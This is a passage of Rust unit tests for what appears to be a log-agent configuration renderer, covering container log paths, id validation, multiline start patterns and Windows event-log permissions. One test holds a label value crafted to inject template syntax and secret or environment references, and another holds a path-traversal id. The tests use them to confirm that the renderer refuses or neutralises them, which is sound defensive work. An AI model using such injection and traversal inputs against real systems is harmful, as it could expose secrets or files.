        spec["sources"]["ctr"]["found"] = json!([{
            "id": id, "name": "app-api", "created": "2026-12-01T10:00:00.5Z", "image": "img:1",
            "labels": {"a": "b\" }} { abort } SECRET[x] {{ y }} $HOME"}, "rotated": 2, "compressed": true,
            "sinceMs": 1_764_000_000_000_i64
        }]);
        let text = render(&spec, &policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        let log = format!("/var/lib/docker/containers/{id}/{id}-json.log");
        assert_eq!(
            value["sources"]["ctr__files_5d20c97e41ab"]["include"],
            json!([
                format!("{log}.2"),
                format!("{log}.1"),
                log,
                format!("/var/lib/hsm-vector/shared/unpacked/{id}/*.log")
            ])
        );
        assert!(
            !text.contains("SECRET[x]") && !text.contains("$HOME"),
            "{text}"
        );
        assert!(text.contains("1764000000000"), "{text}");
        check_rendered(&text, &policy()).unwrap();

        for (what, bad) in [
            ("a path for an id", json!("../../../etc")),
            ("a short id", json!("5d20c97e41ab")),
            ("an upper-case id", json!("A".repeat(64))),
        ] {
            let mut spec = spec.clone();
            spec["sources"]["ctr"]["found"][0]["id"] = bad;
            assert!(render(&spec, &policy()).is_err(), "{what}");
        }
    }

    /// Ids the rendering makes are not the server's to use.
    #[test]
    fn an_id_the_rendering_makes_is_refused() {
        let text = module_containers().to_string();
        for suffix in [
            &crate::docker_files::SUFFIXES[..],
            &["__files_0123456789ab"],
        ]
        .concat()
        {
            let spec = text.replace("\"ctr\"", &format!("\"ctr{suffix}\""));
            let spec: Value = serde_json::from_str(&spec).unwrap();
            assert!(render(&spec, &policy()).is_err(), "{suffix}: accepted");
        }
    }

    /// A container source takes a start pattern as a file source does (#2118, 0.18.18).
    #[test]
    fn a_start_pattern_joins_the_lines_of_a_container_source() {
        let pattern = r"^\d{4}-\d{2}-\d{2} ";
        let mut spec = module_containers();
        spec["sources"]["ctr"]["startPattern"] = json!(pattern);
        let text = render(&spec, &policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(
            value["transforms"]["ctr__lines"]["starts_when"],
            format!("match(string!(.message), r'{pattern}')")
        );
        assert_eq!(
            value["transforms"]["ctr"]["inputs"],
            json!(["ctr__records"])
        );
        check_rendered(&text, &policy()).unwrap();
        spec["sources"]["ctr"]["startPattern"] = json!(r"^(\d{4}-");
        assert!(render(&spec, &policy()).is_err());
    }

    /// The server's mark tells the computer's own log from an administrator's source of the same
    /// channels: only the first one's refusal is a permission waited for.
    #[test]
    fn only_the_marked_event_log_source_waits_for_the_system_log() {
        let policy =
            Policy::parse_for("{}", Platform::windows(r"C:\ProgramData").unwrap()).unwrap();
        let refusal = |system_log: bool, channels: &[&str]| {
            let events = WindowsEventLogSourceSpec {
                channels: channels.iter().map(|c| c.to_string()).collect(),
                event_query: None,
                system_log,
            };
            check_event_log("source 'src-x'", "src-x", &events, &policy).unwrap_err()
        };
        let both = ["System", "Application"];
        assert!(crate::policy::is_system_log_not_allowed(&refusal(
            true, &both
        )));
        assert!(!crate::policy::is_system_log_not_allowed(&refusal(
            false, &both
        )));
        assert!(refusal(true, &["System", "Security"]).contains("systemLog is the channels"));

        // Never for another product this agent serves, even where the policy allows it.
        let allowed = Policy::parse_for(
            r#"{"eventLogChannels": ["System", "Application"]}"#,
            Platform::windows(r"C:\ProgramData").unwrap(),
        )
        .unwrap();
        let events = WindowsEventLogSourceSpec {
            channels: both.iter().map(|c| c.to_string()).collect(),
            event_query: None,
            system_log: true,
        };
        check_event_log("source 'src-x'", "src-x", &events, &allowed).unwrap();
        let tagged =
            check_event_log("source 'x'", "p2038a1d4-src-x", &events, &allowed).unwrap_err();
        assert!(tagged.contains("own product only"), "{tagged}");
        assert!(!crate::policy::is_system_log_not_allowed(&tagged));
    }
}
